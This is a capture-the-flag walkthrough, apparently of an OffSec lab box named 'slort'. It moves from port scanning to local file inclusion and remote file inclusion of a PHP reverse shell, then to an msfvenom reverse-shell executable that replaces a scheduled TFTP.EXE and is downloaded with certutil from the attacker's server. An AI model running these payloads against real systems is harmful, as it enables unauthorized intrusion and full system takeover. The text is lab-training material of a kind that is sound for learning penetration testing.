## Initial Foothold

Port scan `192.168.197.53`
``` 
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           FileZilla ftpd 0.9.41 beta
| ftp-syst: 
|_  SYST: UNIX emulated by FileZilla
135/tcp   open  msrpc?
139/tcp   open  netbios-ssn?
445/tcp   open  microsoft-ds?
3306/tcp  open  mysql         MariaDB 10.3.24 or later (unauthorized)
4443/tcp  open  http          Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6)
|_http-server-header: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://192.168.197.53:4443/dashboard/
|_http-favicon: Unknown favicon MD5: 6EB4A43CB64C97F76562AF703893C8FD
5040/tcp  open  unknown
7680/tcp  open  pando-pub?
8080/tcp  open  http          Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6)
|_http-server-header: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
|_http-title: Did not follow redirect to http://192.168.197.53:8080/dashboard/
|_http-open-proxy: Proxy might be redirecting requests
|_http-favicon: Unknown favicon MD5: 6EB4A43CB64C97F76562AF703893C8FD
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
49664/tcp open  unknown
49665/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49669/tcp open  unknown

```
Ports
- 3306 (mysql) - cannot login
```
┌──(kali㉿kali)-[~/offsec/slort]
└─$ mysql -u root -p -h 192.168.197.53 --skip-ssl
Enter password: 
ERROR 1130 (HY000): Host '192.168.45.160' is not allowed to connect to this MariaDB server
```
- 21 (ftp) - password required for anonymous
```
┌──(kali㉿kali)-[~/offsec/slort]
└─$ ftp anonymous@192.168.197.53
Connected to 192.168.197.53.
220-FileZilla Server version 0.9.41 beta
220-written by Tim Kosse (Tim.Kosse@gmx.de)
220 Please visit http://sourceforge.net/projects/filezilla/
331 Password required for anonymous
Password: 
530 Login or password incorrect!
ftp: Login failed
ftp> 
```
- 139, 445 (smb) - failed to enumerate
```
┌──(kali㉿kali)-[~/offsec/slort]
└─$ smbclient -L //192.168.197.53/ -N    
session setup failed: NT_STATUS_ACCESS_DENIED
┌──(kali㉿kali)-[~/offsec/slort]
└─$ enum4linux  192.168.197.53 -A -Gm -R -t 15
```

- 4443 (web) - XAMPP default site. Can't access phpMyAdmin page. However there is something under /site/ directory.

We enumerate phpMyInfo page.

| Directive         | Local Value | Master Value |
| ----------------- | ----------- | ------------ |
| allow_url_fopen   | On          | On           |
| allow_url_include | On          | On           |
This means we should test for local and remote file inclusion vulnerabilities.

| USERNAME    | rupert          |
| ----------- | --------------- |
| USERPROFILE | C:\Users\rupert |
We also managed to get user rupert.

We try out LFI under the site directory by going to this url on firefox.
```
http://192.168.197.53:4443/site/index.php?page=../../../../../../../../../../users/rupert/Desktop/local.txt
0814f3fe1053ac7b348b1c0dca3e8525 
```

We will test out RFI now. We use Ivan PHP reverse shell since its a windows box. 
```
┌──(kali㉿kali)-[~/offsec/slort]
└─$ nano php-rev.php  

┌──(kali㉿kali)-[~/offsec/slort]
└─$ python -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

#On Firefox
http://192.168.197.53:4443/site/index.php?page=http://192.168.45.160/php-rev.php
```

Catch a reverse shell on penelope port 445
## Privesc

```
PS C:\Windows\Temp> whoami /all

USER INFORMATION
----------------

User Name    SID                                           
============ ==============================================
slort\rupert S-1-5-21-2032240294-1210393520-1520670448-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes                                        
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```

New non-default directory called backup.
```
PS C:\> ls


    Directory: C:\


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         7/20/2020   7:08 AM                Backup                                                               
d-----         12/7/2019   1:14 AM                PerfLogs                                                             
d-r---          5/4/2022   1:06 AM                Program Files                                                        
d-r---         12/3/2021   8:22 AM                Program Files (x86)                                                  
d-r---         12/3/2021   8:29 AM                Users                                                                
d-----          5/4/2022   1:52 AM                Windows                                                              
d-----         6/12/2020   8:11 AM                xampp                                                                
-a----        12/16/2026   8:36 AM           2694 output.txt                                                           


PS C:\> cd Backup
PS C:\Backup> ls


    Directory: C:\Backup


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         6/12/2020   7:45 AM          11304 backup.txt                                                           
-a----         6/12/2020   7:45 AM             73 info.txt                                                             
-a----         6/23/2020   7:49 PM          73802 TFTP.EXE                                                             


PS C:\Backup> cat info.txt
Run every 5 minutes:
C:\Backup\TFTP.EXE -i 192.168.234.57 get backup.txt
```

We have full control over TFTP.EXE. However, we do not know which user is executing TFTP.EXE
```
PS C:\Backup> icacls TFTP.EXE
TFTP.EXE BUILTIN\Users:(I)(F)
         BUILTIN\Administrators:(I)(F)
         NT AUTHORITY\SYSTEM:(I)(F)
         NT AUTHORITY\Authenticated Users:(I)(M)

Successfully processed 1 files; Failed processing 0 files
```

On kali we generate TFTP.EXE as a reverse shell.
```
┌──(kali㉿kali)-[~/offsec/slort]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.160 LPORT=135 -f exe -o TFTP.EXE   
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: TFTP.EXE

┌──(kali㉿kali)-[~/offsec/slort]
└─$ python -m http.server 80           
```

On windows, rename the old file and certutil the reverse shell exe that we hosted.
```
PS C:\Backup> mv TFTP.EXE TFTP.EXE.BAK
PS C:\Backup> certutil -urlcache -f http://192.168.45.160/TFTP.EXE TFTP.EXE
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

Wait 5 minutes and we get admin on penelope port 135
```
C:\WINDOWS\system32>whoami
whoami
slort\administrator
```